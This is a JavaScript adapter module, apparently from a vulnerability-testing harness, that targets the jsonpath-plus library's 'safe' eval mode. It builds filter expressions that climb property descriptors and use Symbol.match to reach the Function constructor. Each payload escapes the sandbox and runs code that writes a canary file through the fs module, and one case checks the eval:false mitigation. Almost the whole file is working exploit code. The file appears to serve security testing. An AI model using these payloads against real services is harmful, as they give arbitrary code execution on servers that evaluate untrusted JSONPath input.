// Adapter: jsonpath-plus (default eval:"safe").
// The nested-filter fast path in _trace reads valObj2[m][nested[1]] without
// the SafeEval MemberExpression guard; the payloads below turn that into a
// Function-constructor escape via a property descriptor and @@match.
const path = require('path');
const fs = require('fs');

function resolvePackage(modulePath) {
    const abs = path.resolve(modulePath);
    if (fs.existsSync(path.join(abs, 'package.json'))) return abs;
    const nested = path.join(abs, 'node_modules', 'jsonpath-plus');
    if (fs.existsSync(path.join(nested, 'package.json'))) return nested;
    throw new Error(`jsonpath-plus package not found under ${abs}`);
}

function load(modulePath) {
    const pkgRoot = resolvePackage(modulePath);
    const { JSONPath } = require(pkgRoot);
    const pkg = require(path.join(pkgRoot, 'package.json'));
    return { JSONPath, version: pkg.version };
}

const DESC_REGEXP = `@.getOwnPropertyDescriptor(@.getPrototypeOf(@.getOwnPropertyDescriptor(@.getPrototypeOf(/x/), 'constructor').value), 'constructor')`;
const DESC_ARRAY = `@.getOwnPropertyDescriptor(@.getPrototypeOf(@.getOwnPropertyDescriptor(@.getPrototypeOf([]), 'constructor').value), 'constructor')`;
const SYM_MATCH = `@.getOwnPropertySymbols(@.getPrototypeOf(/x/))[0]`;

function escapeExpression(body, desc) {
    const receiver = `@.defineProperty(@.create(null), ${SYM_MATCH}, ${desc})`;
    return `$..[?(@.constructor[( ${JSON.stringify(body)}.match(${receiver})() )])]`;
}

function canaryBody(ctx, tail) {
    const write = `process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(ctx.canary)},${JSON.stringify(ctx.marker)})`;
    return `return ${write},${tail}`;
}

function evalPath(loaded, expr, json, extra = {}) {
    return loaded.JSONPath({ path: expr, json, wrap: false, ...extra });
}

module.exports = {
    name: 'jsonpath-plus',
    load,
    payloads: [
        {
            id: 'baseline',
            baseline: true,
            run: (loaded) => evalPath(loaded, '$.c[?(@ > 1)]', { a: { b: 1 }, c: [1, 2, 3] }),
        },
        {
            id: 'nested-filter-symbol-match',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_REGEXP), [{}]),
        },
        {
            id: 'nested-filter-array-ctor',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_ARRAY), [{}]),
        },
        {
            id: 'nested-filter-mixed-json',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_REGEXP), { a: { b: 1 } }),
        },
        {
            id: 'nested-filter-primitive-json',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_REGEXP), [1, 2]),
        },
        {
            id: 'nested-filter-proto',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_REGEXP).replace('@.constructor[', '@.__proto__['), [{}]),
        },
        {
            id: 'direct-constructor',
            run: (loaded) => evalPath(loaded, '$[?(@.constructor)]', [{}]),
        },
        {
            id: 'eval-false-mitigation',
            run: (loaded, ctx) => evalPath(loaded, escapeExpression(canaryBody(ctx, "'name'"), DESC_REGEXP), [{}], { eval: false }),
        },
    ],
};
